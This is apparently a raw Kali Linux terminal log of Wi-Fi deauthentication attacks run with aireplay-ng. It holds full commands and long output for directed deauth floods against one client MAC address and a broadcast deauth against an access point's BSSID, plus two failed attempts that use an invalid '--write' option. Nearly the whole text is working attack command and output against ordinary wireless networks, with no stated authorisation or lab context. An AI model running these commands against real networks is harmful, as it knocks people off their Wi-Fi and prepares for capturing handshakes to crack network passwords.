14:38:28  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [18|61 ACKs]
14:38:29  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:29  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:30  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:30  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:31  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:31  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|58 ACKs]
14:38:32  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:33  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:33  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|58 ACKs]
14:38:34  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:34  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|59 ACKs]
14:38:35  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:35  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [19|61 ACKs]
14:38:36  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:36  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:37  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:38  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [36|64 ACKs]
14:38:38  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [60|60 ACKs]
14:38:39  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [22|59 ACKs]
14:38:39  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:40  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:40  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:41  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:41  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:42  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:42  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:43  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:44  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:44  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:45  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|58 ACKs]
14:38:45  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:46  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:46  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:38:47  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:38:47  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:48  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:38:49  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:49  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:50  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:50  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:51  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:51  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 1|62 ACKs]
14:38:52  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 5|64 ACKs]
14:38:52  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:53  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:38:54  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:38:54  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:38:55  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:55  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [26|62 ACKs]
14:38:56  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:56  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:38:57  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:38:57  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [21|61 ACKs]
14:38:58  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 4|64 ACKs]
14:38:59  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:38:59  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:39:00  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:00  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:01  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:01  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:39:02  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:39:02  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:03  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:04  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:04  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:39:05  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|65 ACKs]
14:39:05  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:06  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:06  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:07  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:39:07  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:08  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:39:08  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:39:09  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:10  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:39:10  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:11  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:11  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:39:12  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:12  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:39:13  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:13  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:14  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:39:15  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:39:15  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 1|62 ACKs]
14:39:16  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:16  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:17  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:39:17  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [16|61 ACKs]
14:39:18  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:39:18  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:19  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|59 ACKs]
14:39:20  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:20  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:21  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [10|63 ACKs]
14:39:21  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [26|64 ACKs]
14:39:22  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 5|57 ACKs]
14:39:22  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:39:23  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:39:23  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:39:24  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:39:24  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:39:25  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|59 ACKs]
14:39:26  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|65 ACKs]
14:39:26  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:27  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:27  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:39:28  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:39:28  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:29  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:39:29  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:39:30  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|57 ACKs]
14:39:31  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:31  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:32  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|58 ACKs]
14:39:32  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:39:33  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:39:33  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:34  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|65 ACKs]
14:39:34  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:35  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:36  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:36  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:39:37  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:37  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:39:38  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]Ks]
14:39:38  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:39:39  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:39:39  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:39:40  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
^C
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# aireplay-ng --deauth 10000 -a CE:52:60:F9:12:DB  wlan0mon  
14:39:47  Waiting for beacon frame (BSSID: CE:52:60:F9:12:DB) on channel 2
NB: this attack is more effective when targeting
a connected wireless client (-c <client's mac>).
14:39:47  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:47  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:48  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:48  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:49  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:49  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:50  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:50  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:51  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:51  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:52  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:52  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:53  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:53  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:53  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:54  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:54  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:55  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:55  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:56  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:56  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:57  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:57  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:58  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:58  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:59  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:39:59  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:00  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:00  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:01  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:01  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:02  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:02  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:03  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:03  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:04  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:04  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:05  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:05  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:06  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:06  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:07  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:07  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:08  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:08  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:08  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:09  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:09  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:10  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:10  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:11  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:11  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:12  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:12  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:13  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:13  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:14  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:14  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:15  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:15  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:16  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:16  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:17  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:17  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:17  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:18  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
14:40:18  Sending DeAuth (code 7) to broadcast -- BSSID: [CE:52:60:F9:12:DB]
^C
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# aireplay-ng --deauth 10000 -a CE:52:60:F9:12:DB -c 12:D6:91:2E:18:10 --write apple wlan0mon
aireplay-ng: unrecognized option '--write'
"aireplay-ng --help" for help.
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# aireplay-ng --deauth 10000 -a CE:52:60:F9:12:DB -c 12:D6:91:2E:18:10 --write apple wlan0mon
aireplay-ng: unrecognized option '--write'
"aireplay-ng --help" for help.
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# aireplay-ng --deauth 10000 -a CE:52:60:F9:12:DB -c 12:D6:91:2E:18:10 wlan0mon              
14:42:28  Waiting for beacon frame (BSSID: CE:52:60:F9:12:DB) on channel 2
14:42:29  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [20|64 ACKs]
14:42:29  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [64|64 ACKs]
14:42:30  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [62|64 ACKs]
14:42:31  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [63|63 ACKs]
14:42:31  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [63|61 ACKs]
14:42:32  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [61|63 ACKs]
14:42:32  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [38|64 ACKs]
14:42:33  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 5|63 ACKs]
14:42:33  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:42:34  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:42:34  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|65 ACKs]
14:42:35  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:42:36  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:42:36  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:42:37  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:42:37  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|64 ACKs]
14:42:38  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:42:38  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 2|63 ACKs]
14:42:39  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:42:40  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:42:40  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:42:41  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:42:41  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:42:42  Sending 64 directed DeAuth (code 7). ^CMAC: [12:D6:91:2E:18:10] [ 0|22 ACKs]
